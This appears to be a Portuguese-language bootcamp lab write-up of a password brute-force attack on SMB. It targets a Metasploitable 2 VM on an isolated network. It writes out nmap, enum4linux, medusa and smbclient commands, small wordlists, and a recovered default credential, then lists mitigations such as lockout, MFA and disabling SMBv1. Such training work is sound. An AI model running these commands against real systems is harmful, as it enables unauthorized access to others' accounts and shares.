🔐 Simulação de Ataque de Força Bruta em SMB com Medusa e Kali Linux
Projeto prático do Bootcamp Santander — Cibersegurança do Zero à Prática (DIO). O objetivo foi simular, em laboratório isolado e controlado, um ataque de força bruta de senhas contra o serviço SMB (compartilhamento de arquivos), usando o Kali Linux e a ferramenta Medusa, e documentar tanto o ataque quanto as formas de defesa.

⚠️ Aviso ético e legal: todos os testes foram feitos nas minhas próprias máquinas virtuais, numa rede isolada, sem acesso à internet. Executar ataques contra sistemas de terceiros sem autorização é crime no Brasil (Lei nº 12.737/2012). Este material tem fim exclusivamente educacional.

🧪 Ambiente (laboratório)
Máquina	Papel	SO	Rede
Kali Linux	Atacante	Kali 2026.3	host-only (isolada)
Metasploitable 2	Alvo vulnerável	Ubuntu (Samba 3.0.20)	host-only (isolada)
Virtualizador: VirtualBox, com as duas VMs numa rede host-only (sem saída para a internet).
IPs: Atacante (Kali) 192.168.56.102 · Alvo (Metasploitable) 192.168.56.101.
Isolamento confirmado: da Kali, ping no alvo responde; ping 8.8.8.8 retorna Network is unreachable.
🔎 Passo 1 — Reconhecimento (varredura de portas)
Identificar quais serviços estão expostos no alvo:

nmap -sV 192.168.56.101
Resultado relevante — o SMB está aberto:

139/tcp  open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
A máquina expõe vários outros serviços vulneráveis (http, ftp, mysql, etc.), mas o foco deste projeto é o SMB.

🕵️ Passo 2 — Enumeração do SMB
Levantar informações do SMB (usuários, grupos e compartilhamentos) antes de atacar:

enum4linux -a 192.168.56.101
Isso revela usuários válidos no sistema (ex.: msfadmin, user, service...), que são usados para montar a lista de alvos do ataque.

📝 Passo 3 — Criação das wordlists
Força bruta precisa de duas listas: usuários e senhas.

usuarios.txt

msfadmin
user
admin
root
service
senhas.txt

123456
password
msfadmin
admin
root
🗡️ Passo 4 — Ataque de força bruta com o Medusa
Testar todas as combinações de usuário × senha contra o SMB:

medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M smbnt
-h alvo · -U lista de usuários · -P lista de senhas · -M smbnt módulo SMB.
Resultado: o Medusa encontrou uma credencial válida (ACCOUNT FOUND):

ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
✅ Passo 5 — Validação do acesso com o smbclient
Confirmar que a credencial descoberta realmente dá acesso ao SMB.

Listar os compartilhamentos:

smbclient -L //192.168.56.101/ -U msfadmin
Sharename   Type   Comment
---------   ----   -------
print$      Disk   Printer Drivers
tmp         Disk   oh noes!
opt         Disk
IPC$        IPC    IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin    Disk   Home Directories
Entrar em um compartilhamento e listar o conteúdo:

smbclient //192.168.56.101/tmp -U msfadmin -m NT1
smb: \> ls
  .                 D   0  ...
  4400.jsvc_up      R   0  ...
  .X0-lock          HR 11  ...
💡 Detalhe técnico: o Samba do alvo é a versão antiga 3.0.20, que só fala SMB1. O smbclient moderno usa SMB2/3 por padrão, então foi preciso forçar o protocolo antigo com -m NT1 para conseguir conectar ao compartilhamento.

Acesso validado. ✔️

🛡️ Como se defender desse ataque (mitigação)
O ataque só funcionou por causa de uma senha fraca e padrão. Medidas de defesa:

Senhas fortes e únicas — nada de msfadmin/msfadmin, 123456, padrões de fábrica.
Bloqueio por tentativas (account lockout) — travar a conta após X falhas de login derruba a força bruta.
MFA (autenticação de múltiplos fatores) — mesmo com a senha certa, o atacante não entra sem o segundo fator.
Desativar o SMBv1 e manter o Samba atualizado — a versão 3.0.20 é cheia de falhas conhecidas.
Segmentação de rede e firewall — não expor o SMB (139/445) para redes não confiáveis.
Monitoramento e detecção — ferramentas como fail2ban e análise de logs de autenticação identificam e bloqueiam rajadas de tentativas falhas (padrão típico de brute force).
🤔 Reflexões finais (extras)
IA e MFA: a IA acelera tanto o ataque (gerando wordlists inteligentes) quanto a defesa (detectando padrões anômalos de login). O MFA continua sendo uma das barreiras mais eficazes contra força bruta, porque a senha sozinha deixa de bastar.
Limitações em interfaces web: em formulários de login web, CAPTCHA, rate limiting e lockout dificultam muito a automação da força bruta.
Falsos positivos: uma ferramenta pode reportar "sucesso" por respostas ambíguas do servidor; sempre vale validar o acesso de fato (como foi feito aqui com o smbclient).
🧰 Ferramentas utilizadas
nmap · enum4linux · medusa · smbclient — todas nativas do Kali Linux.

Projeto desenvolvido para fins educacionais no Bootcamp Santander — Cibersegurança do Zero à Prática (DIO).

